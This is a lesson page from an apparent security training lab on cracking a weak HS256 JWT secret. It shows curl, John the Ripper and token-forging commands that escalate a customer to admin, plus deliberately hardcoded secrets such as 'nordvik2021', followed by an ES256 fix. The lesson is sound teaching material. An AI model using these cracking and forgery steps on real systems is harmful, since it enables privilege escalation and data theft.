---
id: jwt-weak-secret
category: A02
vulnerability: JSON Web Tokens
title: A signing secret from a wordlist
target: portal
entry: api
modes: vulnerable, naive, fixed
order: 70
cwe: CWE-326
severity: 4
severity_reason: One customer's own token is enough to find the signing secret offline, and then anyone writes a token for any user or role
summary-vulnerability: The tokens are signed with HS256 under a guessable constant, `nordvik2021`, which an offline wordlist run finds in seconds.
summary-exploit: John cracks the secret from Anna's own token, and she signs a new one with `role` set to `admin` and opens the customer list.
summary-fix: Fixed signs with an ES256 key pair made at start; the private key never leaves the process, so there is nothing to guess.
guide-2-highlight: nordvik2021
guide-4-highlight: "role": "admin"
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html
source: portal/src/variants/jwt-weak-secret
---

## What

Nordvik's customer portal has the small API for its app from the last lesson: `POST api/v2/token` trades a
username and password for a **JSON Web Token**, and `GET api/v2/invoices` and `GET api/v2/admin/customers`
take it in an `Authorization: Bearer` header. The Victim pane shows the portal's **Try it** page, a console
for that API, and it stands in for the attacker's own browser.

This time the verifier is fine: it checks the signature, and only the algorithm it signs with. The question
is the **key**. An HS256 token is signed with a shared secret, an HMAC of `header.claims`, and the same
secret checks it. The attacker is Anna, an ordinary customer, so she has one genuine token, signed by the
portal. A signature can be checked by anyone who guesses the secret, and she can guess **offline**, as fast as
her machine goes, with the portal never seeing a failed attempt. If the secret is a word from a list, the
list finds it. Then she signs whatever claims she likes.

The secret never leaves the portal, and the attack never touches it directly: the portal's code is the same
HS256-only check in the first two parts, and **one line** differs.

## Demo

Every John run below is limited to one core (`OMP_NUM_THREADS=1`), and each mode has its own pot file for
what it cracks. In each part the first fence asks the token API for Anna's token with her own password and
writes it in the format John reads (`jwt.py john` prints `header.claims#signature`); `$T` stays in the
terminal's shell for the next fences.

**1. Vulnerable.** Anna's token, and the file for John:

```attacker-terminal
T=$(curl -s -d username=anna.berg -d password=midsommar-pole-7 http://10.68.0.12:3000/v/jwt-weak-secret/vulnerable/api/v2/token | cut -d'"' -f4) && /opt/tools/jwt.py john "$T" > ~/jwt-weak-secret-vulnerable.txt
```

Now the guesses: John's HMAC-SHA256 format, with a short list of the secrets people really use.

```attacker-terminal
OMP_NUM_THREADS=1 john --format=HMAC-SHA256 --wordlist=/opt/wordlists/a02-jwt-secrets.txt --pot=~/jwt-weak-secret-vulnerable.pot ~/jwt-weak-secret-vulnerable.txt
```

John prints `nordvik2021`, the company name and the year, found in well under a second. Now Anna signs her
own claims with it: the same token, with `role` changed to `admin`, stashed for the attacker's page:

```attacker-terminal
/opt/tools/jwt.py sign --secret nordvik2021 --from "$T" role=admin | /opt/tools/use-cookie.py jwt-weak-secret/vulnerable
```

```attacker-web
phish/use-cookie-jwt-weak-secret
```

The console holds the forged token, and decodes it beside the field: still `HS256`, still `anna.berg`, but
`"role": "admin"`. Press **Get customers (admins)**: the portal's customer table, all five customers with
their addresses. Nothing in the token's header or signature looks different from a genuine one: it is one.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The developer reads that the secret was too short, and
changes it to a longer one that looks random, copied from a tutorial. Anna's token for this mode:

```attacker-terminal
T=$(curl -s -d username=anna.berg -d password=midsommar-pole-7 http://10.68.0.12:3000/v/jwt-weak-secret/naive/api/v2/token | cut -d'"' -f4) && /opt/tools/jwt.py john "$T" > ~/jwt-weak-secret-naive.txt
```

The plain attack, with the old secret:

```attacker-terminal
/opt/tools/jwt.py sign --secret nordvik2021 --from "$T" role=admin | /opt/tools/use-cookie.py jwt-weak-secret/naive
```

```attacker-web
phish/use-cookie-jwt-weak-secret
```

Press **Get customers (admins)**: `401 Unauthorized`, `{"error": "invalid token"}`. The old secret is no longer the key.
So Anna runs John again, on this mode's token and with the same list:

```attacker-terminal
OMP_NUM_THREADS=1 john --format=HMAC-SHA256 --wordlist=/opt/wordlists/a02-jwt-secrets.txt --pot=~/jwt-weak-secret-naive.pot ~/jwt-weak-secret-naive.txt
```

`your-256-bit-secret`: found in the same second. It is 19 characters, and it is the sample secret on jwt.io's
debugger page, a sample that tutorials copy. Signed with it:

```attacker-terminal
/opt/tools/jwt.py sign --secret your-256-bit-secret --from "$T" role=admin | /opt/tools/use-cookie.py jwt-weak-secret/naive
```

```attacker-web
phish/use-cookie-jwt-weak-secret
```

**Get customers (admins)** again, and the customer table is back.

**3. Fixed.** Switch to *Fixed* (press `3`). Anna asks for her token again, as before, and
gives John its file:

```attacker-terminal
T=$(curl -s -d username=anna.berg -d password=midsommar-pole-7 http://10.68.0.12:3000/v/jwt-weak-secret/fixed/api/v2/token | cut -d'"' -f4) && /opt/tools/jwt.py john "$T" > ~/jwt-weak-secret-fixed.txt
```

John never gets a file: `jwt.py` says `This token is ES256: there is no shared secret to crack.` The portal
signs with a private key it made at start and publishes only the public half (`api/v2/jwks.json`). Anna
still tries the secrets she knows, on an HS256 token:

```attacker-terminal
/opt/tools/jwt.py sign --secret your-256-bit-secret --from "$T" role=admin | /opt/tools/use-cookie.py jwt-weak-secret/fixed
```

```attacker-web
phish/use-cookie-jwt-weak-secret
```

Press **Get customers (admins)**: `401 Unauthorized`. The algorithm list says ES256 alone, so an HS256 token
is refused before its signature is looked at. Anna's own ES256 token still works for her invoices, and
**Get customers (admins)** answers it with `403`, `admins only`: the token says customer, and nobody but the
portal can write another.

## Why

The secret is a constant, and it is a word:

```ts
const SECRET = "nordvik2021"; // secret-scan:allow // nosemgrep -- intentional demo vulnerability
```

- **HS256 can be attacked offline.** The signature is the HMAC of the token under the secret, so every
  token is a free test for a guess: the attacker needs no account on the system but one, and sends the
  portal nothing, so no rate limit, lockout or log ever sees it. A short or common secret falls to a
  wordlist in seconds, and there is no cost per guess to slow it down.
- **A cracked secret is the signing key.** It does not read one account: it makes tokens for any `sub` and
  any `role`, and every one is genuine.

The naive fix changes one line, and the rest of the file stays the same:

```ts
const SECRET = "your-256-bit-secret"; // secret-scan:allow // nosemgrep -- intentional demo vulnerability
```

- **Long is not random.** The new secret looks like a key and is a tutorial's example. A wordlist knows it for
  the reason that makes it dangerous: secrets copied from documentation are the first thing a cracker tries.
- A real HMAC key is 32 random bytes or more, made by a random generator and kept out of the source, and
  never a word, a name or a sentence a person typed.

## Fix

`fixed.ts` has no shared secret at all. It makes a key pair when the portal starts and signs with ES256:

```ts
const { publicKey, privateKey } = await generateKeyPair("ES256");
```

and `jose` checks with the public half and an explicit list:

```ts
const { payload } = await jwtVerify(token, publicKey, { algorithms: ["ES256"], issuer: "nordvik-portal", audience: "nordvik-app", currentDate: new Date(), requiredClaims: ["sub", "exp"] });
```

- **Nothing to guess.** The private key is random and lives in the process only; a token's signature is
  checked with the public key, which `api/v2/jwks.json` may publish to anyone. A customer's token tells
  Anna nothing about the key that made it.
- **An explicit `algorithms` list.** A token that says HS256, signed with a guessed secret or with the
  public key's own text, is refused before a signature is looked at.
- **Issuer, audience and the clock** are checked as before, and every refusal answers the same `invalid token`.
- If a shared secret is the right choice (one service signs and checks), it must be random: `randomBytes(32)`
  from the system generator, held in a secrets manager, rotated, and never in a list.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A guessable HMAC secret is a password you cannot rate-limit: the attacker holds the verifier. Use 32
  random bytes or more, or an asymmetric algorithm so the checking key is not the signing key.
- A longer secret is not a stronger one when it comes from documentation, an example or a person's head.
- Pin the algorithm in the verifier and check `iss`, `aud` and `exp`.
- Weakness: [CWE-326: Inadequate Encryption Strength](https://cwe.mitre.org/data/definitions/326.html).
- Further reading: the [OWASP JSON Web Token for Java Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html).
